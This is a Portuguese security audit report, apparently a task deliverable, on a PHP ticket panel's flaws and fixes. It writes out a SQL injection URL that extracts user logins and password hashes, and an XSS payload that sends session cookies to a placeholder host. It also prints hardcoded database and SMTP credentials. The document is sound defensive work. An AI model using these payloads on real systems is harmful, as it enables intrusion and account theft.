# RELATÓRIO TÉCNICO — LEB-100-A

**Sistema:** Painel de Chamados (NetX ISP) — PHP + mysqli, em produção.
**Escopo da entrega:** `code/config.php`, `code/lib.php`, `code/index.php` alterados in-place.
**Restrições respeitadas:** assinaturas públicas, rotas, rótulos de status, formato do CSV, estrutura HTML da listagem (`id="tabela-chamados"`, colunas na ordem) e a stack mysqli — tudo preservado. Nenhum arquivo renomeado ou movido; nenhuma dependência externa nova.

---

## Resumo

O painel funciona, mas tem **três falhas de segurança de alto impacto** e um **bug de disponibilidade**, além de problemas secundários de credenciais, sessão e performance.

O mais grave é a combinação de (1) **SQL injection** na busca da listagem e (2) a **regra de visibilidade do manifesto que simplesmente não existe no código**: hoje qualquer usuário logado — inclusive um cliente — vê, exporta e abre o chamado de qualquer outro cliente. O manifesto declara essa regra como obrigatória (“cliente só vê os que ele abriu; técnico vê todos”), e o código a viola. Somando a injeção, um cliente comum consegue ler o banco inteiro, incluindo os hashes MD5 das senhas.

Corrigi as falhas em que a correção é segura e cabe dentro do contrato (injeção, controle de acesso, XSS, divisão por zero, segredo SMTP embutido, fixação de sessão). Deixei explicitamente **não corrigidos**, com justificativa, os itens cuja correção exigiria migração de esquema/credenciais ou risco ao contrato sem ganho proporcional (hash MD5, senha de banco embutida, N+1, arquivo temporário do CSV).

Legenda de severidade: `crítica > alta > média > baixa`. Confiança é a probabilidade (0–100) de o problema ser **real**.

---

## F1 — SQL injection na busca da listagem · `seguranca` · **crítica** · confiança 98 · **corrigido**

**Onde:** `code/lib.php:82` (função `listarChamados`), alimentada por `code/index.php:72-73` (`$busca = $_GET['busca']`).

**Mecanismo:** o termo de busca entra sem qualquer tratamento numa query montada por concatenação:
`"$sql .= \" WHERE titulo LIKE '%\" . $busca . \"%'\""`. Como `$busca` vem direto de `$_GET['busca']`, o atacante fecha a string e injeta SQL. Ex.: `index.php?busca=%' UNION SELECT id, login, senha, nome, papel, 1,2,3,4,'2000-01-01' FROM usuarios -- -` devolve, dentro da própria tabela de chamados, as linhas de `usuarios` com login e hash de senha. `set_charset('utf8mb4')` não protege disso — a injeção é sintática, não de charset.

**Impacto:** leitura arbitrária do banco (chamados de todos os clientes + credenciais), a partir de uma conta de cliente comum. Com os hashes MD5 (ver F4), vira comprometimento de contas. Também permite, dependendo do grant do usuário `painel`, escrita/`UNION` destrutivo.

**Correção:** `listarChamados` passou a usar *prepared statement* com parâmetro vinculado (`WHERE titulo LIKE ?`, bind de `'%'.$busca.'%'`). O comportamento de busca por substring — e inclusive o tratamento de `%`/`_` digitados pelo usuário como curinga — é **idêntico** ao anterior; só o canal de dados mudou. Assinatura e retorno preservados.

---

## F2 — Regra de visibilidade do manifesto não é aplicada (IDOR / quebra de regra de negócio) · `seguranca` · **alta** · confiança 95 · **corrigido**

**Onde:** controller `code/index.php` — três pontos: listagem `:73`, detalhe `:52-53`, export `:44-45`. Nenhum consulta o papel/dono.

**Mecanismo:** o manifesto define como contrato obrigatório: *cliente só vê os chamados que ele abriu; técnico vê qualquer um*. No código nada implementa isso.
- Listagem: `listarChamados($db, $busca)` devolve **todos** os chamados e o `index.php` os imprime sem filtrar por `usuario_id`/`papel`.
- Detalhe: `?ver=<id>` chama `verChamado` e exibe qualquer chamado — basta um cliente iterar `ver=101,102,…` para ler ticket alheio (endereço/bairro, descrição, dados de fatura).
- Export: `?export=csv` entrega a **planilha completa** de todos os clientes a qualquer logado.

**Impacto:** vazamento horizontal de dados de clientes (IDOR) e violação direta da regra de negócio declarada. Qualquer um dos quatro usuários-cliente enxerga o suporte dos demais.

**Correção (no controller, para não mexer nas assinaturas públicas de `listarChamados`/`verChamado`/`exportarCsv`):**
- Listagem: após `listarChamados`, se `$papel !== 'tecnico'`, filtro em memória por `usuario_id === $uid`. O retorno da função pública não muda (outros scripts internos continuam recebendo tudo); a restrição é do consumidor web.
- Detalhe: nega quando `$papel !== 'tecnico' && $c['usuario_id'] !== $uid`, devolvendo a **mesma** mensagem de “não encontrado” (não distingue inexistente de proibido, para não vazar existência de id).
- Export: o CSV é o dump completo (uso de back-office: rotina noturna, relatório gerencial, faturamento). Entregá-lo a cliente é exatamente o que a regra proíbe, então o restringi a técnico (403 para cliente) e ocultei o link de exportação para clientes. A função `exportarCsv` em si **não** mudou — a rotina noturna que a chama direto segue intacta.

Uso `!== 'tecnico'` (default-deny): qualquer papel que não seja técnico é tratado como cliente.

---

## F3 — XSS refletido no termo de busca · `seguranca` · **alta** · confiança 97 · **corrigido**

**Onde:** `code/index.php:79` (dentro do atributo `value="..."`) e `:82` (corpo `<p>Resultados para: …</p>`).

**Mecanismo:** `$busca` (vindo de `$_GET['busca']`) era ecoado sem escape. Em `:79` o payload fecha o atributo e injeta script; `index.php?busca="><script>document.location='//x/'+document.cookie</script>` executa no navegador da vítima. Os demais campos exibidos (título, descrição, técnico) já usavam `htmlspecialchars`; a busca era a exceção.

**Impacto:** execução de script no contexto da sessão da vítima (roubo de cookie de sessão, ações em nome dela) via link preparado — agravado porque a sessão não tinha proteção extra (ver F9).

**Correção:** `htmlspecialchars($busca, ENT_QUOTES, 'UTF-8')` aplicado nas duas saídas (variável `$buscaHtml`). `ENT_QUOTES` explícito cobre o contexto de atributo com aspas duplas em qualquer versão de PHP. A estrutura HTML declarada no manifesto não muda.

---

## F4 — Senhas armazenadas em MD5 sem sal · `seguranca` · **alta** · confiança 92 · **reportado, não corrigido**

**Onde:** `code/lib.php:15` (`$hash = md5($senha)` em `autenticar`) e `code/schema.sql:7` (`senha CHAR(32)`).

**Mecanismo:** as senhas são guardadas como MD5 puro (sem sal, sem *stretching*). MD5 é quebrável por rainbow table/força bruta em segundos. Combinado com F1/F2, um atacante extrai os hashes e recupera as senhas em claro (`senha123`, `tecmaster` caem de imediato).

**Impacto:** comprometimento das contas após qualquer leitura da tabela `usuarios`.

**Por que não corrigi agora:** a correção correta (`password_hash`/bcrypt com verificação `password_verify`) **não é in-place segura** neste pacote: exige migrar a coluna `CHAR(32)` → `VARCHAR(255)` (muda `schema.sql`), reprocessar credenciais existentes e alterar o `seed.sql`/fixtures de teste — ou seja, mexe no formato de armazenamento e nos dados, não só no `code/`. O caminho recomendado é um **upgrade transparente**: manter a verificação MD5 legada no login e, a cada autenticação bem-sucedida, regravar com `password_hash` (exigindo antes a ampliação da coluna). Deixei como decisão consciente por ser trabalho com janela de migração, fora do escopo de evolução de uma entrega sem acesso a migração de banco. A assinatura de `autenticar` é compatível com essa evolução futura.

---

## F5 — Senha de produção do banco embutida no código · `seguranca` · **alta** · confiança 85 · **reportado, não corrigido**

**Onde:** `code/config.php:12` — `define('DB_PASS', getenv('DB_PASS') ?: 'N3tX@2013!prod')`.

**Mecanismo:** a senha real do usuário de banco de produção está em texto claro no fonte, como *fallback*. Qualquer pessoa com leitura do repositório/deploy obtém acesso direto ao banco, contornando toda a aplicação.

**Impacto:** acesso ao banco de produção por quem lê o código.

**Por que não removi o fallback:** removê-lo (`?: ''`) quebraria a conexão em ambientes que hoje dependem dele — mudança operacional que pode derrubar produção. A remediação real é **rotacionar** a credencial (ela já deve ser considerada comprometida por estar no fonte) e passar a fornecê-la só via `getenv('DB_PASS')`, removendo o literal num deploy com a variável já configurada. Isso é operação de infraestrutura, não de código, então mantive o comportamento de conexão intacto e registro aqui a ação necessária. (Contraste com F7: lá o segredo não era usado em lugar nenhum, então removê-lo foi seguro.)

---

## F6 — Divisão por zero em `mediaResposta` derruba a listagem · `bug` · **média** · confiança 85 · **corrigido**

**Onde:** `code/lib.php:116` — `return $soma / $qtd;`.

**Mecanismo:** `$qtd` conta linhas com `minutos_resposta IS NOT NULL`. Se nenhuma existir (banco recém-populado, ou todos os chamados ainda “aguardando 1ª resposta” — situação real: 2 dos 5 chamados do seed têm `minutos_resposta NULL`), `$qtd` fica 0. Em PHP 8 (o host roda 8.4), `$soma / 0` lança `DivisionByZeroError` **fatal**. Como `index.php:74` chama `mediaResposta` ao montar a listagem, a tela inteira quebra.

**Impacto:** indisponibilidade da página principal quando não há dado de SLA — exatamente num banco novo ou num momento de muitos chamados sem resposta.

**Correção:** guarda `if ($qtd === 0) return 0.0;` antes da divisão. Mantém o tipo de retorno `float`; `round(0.0)` exibe “0 min”, coerente com “sem medição”.

---

## F7 — Chave da API de SMTP embutida no código · `seguranca` · **média** · confiança 88 · **corrigido**

**Onde:** `code/config.php:15` — antes `define('SMTP_API_KEY', 'netx-smtp-9f83e2c1a7b64d05')`.

**Mecanismo:** credencial da central de e-mail transacional em texto claro no fonte, sem sequer um `getenv`. Vaza para qualquer um que leia o repositório e permite enviar e-mail em nome do ISP (phishing, abuso de reputação).

**Impacto:** uso indevido da conta de e-mail transacional.

**Correção:** passou a `getenv('SMTP_API_KEY') ?: ''`. A constante **não é consumida** em nenhum ponto do `code/` entregue, então remover o literal é seguro e não altera comportamento observável. A chave vazada deve ser rotacionada na central (ação de infra).

---

## F8 — CSV gravado em caminho fixo sob o diretório do site · `seguranca` · **média** · confiança 40 · **reportado, não corrigido**

**Onde:** `code/lib.php:125-150` (`exportarCsv`), gravando `EXPORT_DIR . '/chamados.csv'` (`/var/www/painel/tmp/chamados.csv`).

**Mecanismo:** o export escreve sempre o **mesmo arquivo**, com todos os chamados, dentro da árvore `/var/www/painel`. Dois problemas: (a) se `tmp/` for servido pelo webserver, `…/tmp/chamados.csv` fica baixável **sem autenticação** e contém o dump completo — contornando F2; (b) nome fixo = condição de corrida entre exportações simultâneas e arquivo residual com dados sensíveis em disco.

**Impacto:** possível exposição do dump completo sem login (depende da configuração do webserver) e vazamento de arquivo residual.

**Por que não corrigi:** a confiança é baixa porque o pior caso depende de o `tmp/` estar publicado — o que não é determinável só pelo `code/`. E a correção limpa (gravar via `php://output`/`php://temp`, sem tocar o disco) muda o **efeito colateral** de `exportarCsv` — o manifesto cita uma “rotina noturna de exportação” que pode depender justamente do arquivo em `EXPORT_DIR`. Mudar isso arrisca o contrato dessa rotina sem evidência de ganho. Recomendo: mover `EXPORT_DIR` para fora do docroot e restringir permissões; só então considerar o streaming direto. O vetor web mais provável (cliente baixando o CSV completo) já foi fechado em F2.

---

## F9 — Sessão sem renovação de id no login (session fixation) · `seguranca` · **baixa** · confiança 60 · **corrigido**

**Onde:** `code/index.php:23-28` — a sessão recebia `uid`/`papel` sobre o mesmo id de sessão pré-login.

**Mecanismo:** sem `session_regenerate_id`, um atacante que fixe o id de sessão da vítima (via cookie plantado) herda a sessão autenticada quando ela faz login. É um vetor de menor probabilidade (exige plantar o cookie antes), daí a confiança/severidade moderadas.

**Correção:** `session_regenerate_id(true)` imediatamente após a autenticação bem-sucedida e antes de gravar `$_SESSION`. Mudança de uma linha, sem efeito no contrato.

---

## F10 — N+1 de consultas para resolver o nome do técnico · `performance` · **baixa** · confiança 80 · **reportado, não corrigido**

**Onde:** `code/lib.php:89` (laço de `listarChamados`) e `:137` (laço de `exportarCsv`), via o helper `tecnicoNome` (`:64-72`), que faz um `SELECT` por chamado.

**Mecanismo:** para cada chamado listado/exportado dispara-se uma query extra em `usuarios`. São N+1 consultas; numa listagem de milhares de chamados vira um gargalo linear.

**Impacto:** latência proporcional ao número de chamados na listagem e no export.

**Por que não corrigi:** o ganho real hoje é nulo (poucas linhas) e a correção adequada — `LEFT JOIN usuarios` com `COALESCE(nome,'-')` — reescreve as queries de duas funções públicas e precisa reproduzir exatamente o `'-'` para técnico nulo e o shape de colunas retornado (contrato: itens incluem todas as colunas de `chamados` + `tecnico_nome`). Preferi não assumir esse risco de contrato por uma otimização sem pressão. Recomendo o JOIN quando o volume crescer; a assinatura permite fazê-lo sem quebra.

---

## F11 — Concatenação de inteiro em SQL em `tecnicoNome`/`verChamado` · `qualidade` · **baixa** · confiança 20 · **reportado, não corrigido**

**Onde:** `code/lib.php:69` (`tecnicoNome`) e `:100` (`verChamado`) — `… WHERE id = ' . $tecnicoId` / `. $id`.

**Mecanismo:** parece SQL injection, mas **não é explorável no estado atual**: ambos os parâmetros são tipados (`?int`/`int`) e o PHP coage o valor a inteiro antes de chegar à concatenação; os chamadores ainda fazem `(int)` explícito. Então o que entra na query é sempre um inteiro. Reporto por transparência e como *defense-in-depth*: é um padrão frágil que viraria injeção real se um dia alguém adicionar `declare(strict_types=1)` + passar string, ou chamar o helper com entrada não sanitizada.

**Impacto:** nenhum hoje; risco latente de manutenção.

**Por que não corrigi:** trocar por *prepared statement* aqui é cosmético e sem defeito real a sanar; preferi concentrar a mudança nos pontos que de fato falham e não inflar o diff. Registrado para a próxima manutenção que tocar nessas funções.

---

## Decisões — o que deliberadamente **não** mudei, e por quê

- **Hash MD5 (F4) e senha de banco embutida (F5):** não alterados por exigirem migração de esquema/credenciais e rotação de segredo — operação com janela e acesso a banco, fora do escopo de uma evolução só de `code/` que não pode quebrar a conexão de produção. Ações recomendadas descritas em F4/F5.
- **CSV para cliente = 403, não CSV filtrado:** considerei gerar para o cliente um CSV só com os chamados dele (preservaria a rota para todos). Rejeitei: duplicaria a lógica de `exportarCsv` no controller com risco de divergência do formato exato (cabeçalho, rótulos, ordem por `id`), e o export é, por natureza e pela própria descrição do manifesto, um recurso de back-office (rotina noturna, relatório gerencial, faturamento). Restringir a técnico é o menor risco e honra a regra de visibilidade.
- **`mediaResposta` continua agregando sobre TODOS os chamados** mesmo para cliente: é um KPI global no topo do painel (um único número agregado), não “ver um chamado”, logo não fere a regra de visibilidade; além disso a assinatura pública não aceita filtro por usuário. Mantido como está.
- **`SELECT *` mantido** em `listarChamados`/`verChamado`/`exportarCsv`: estreitar colunas reduziria dados retornados e poderia quebrar consumidores internos que esperam o shape completo (o manifesto diz “cada item inclui `tecnico_nome`”, somado às demais colunas). Over-fetch leve é preferível a arriscar o contrato.
- **`rotuloPrioridade` e `formatarStatus` não refatorados:** a lógica aninhada é feia, mas os **rótulos textuais são contrato de valor** (o relatório gerencial casa por texto). Qualquer refatoração aqui é risco puro sobre strings sem ganho funcional. `formatarStatus` retornar “Resolvido” no `else` cobre só `1/2/3`, que é exatamente o domínio declarado — mantido.
- **Helper `tecnicoNome` preservado:** não é função pública do manifesto, mas é interno e pode ter chamadores não visíveis no pacote; não removi nem alterei sua assinatura.
- **N+1 (F10) e arquivo temporário do CSV (F8):** mantidos pelos motivos de risco/escopo detalhados nos respectivos blocos.
- **Stack e camada de dados (mysqli), nomes/assinaturas, rotas, formato do CSV e estrutura HTML:** intocados, conforme §6 da tarefa.
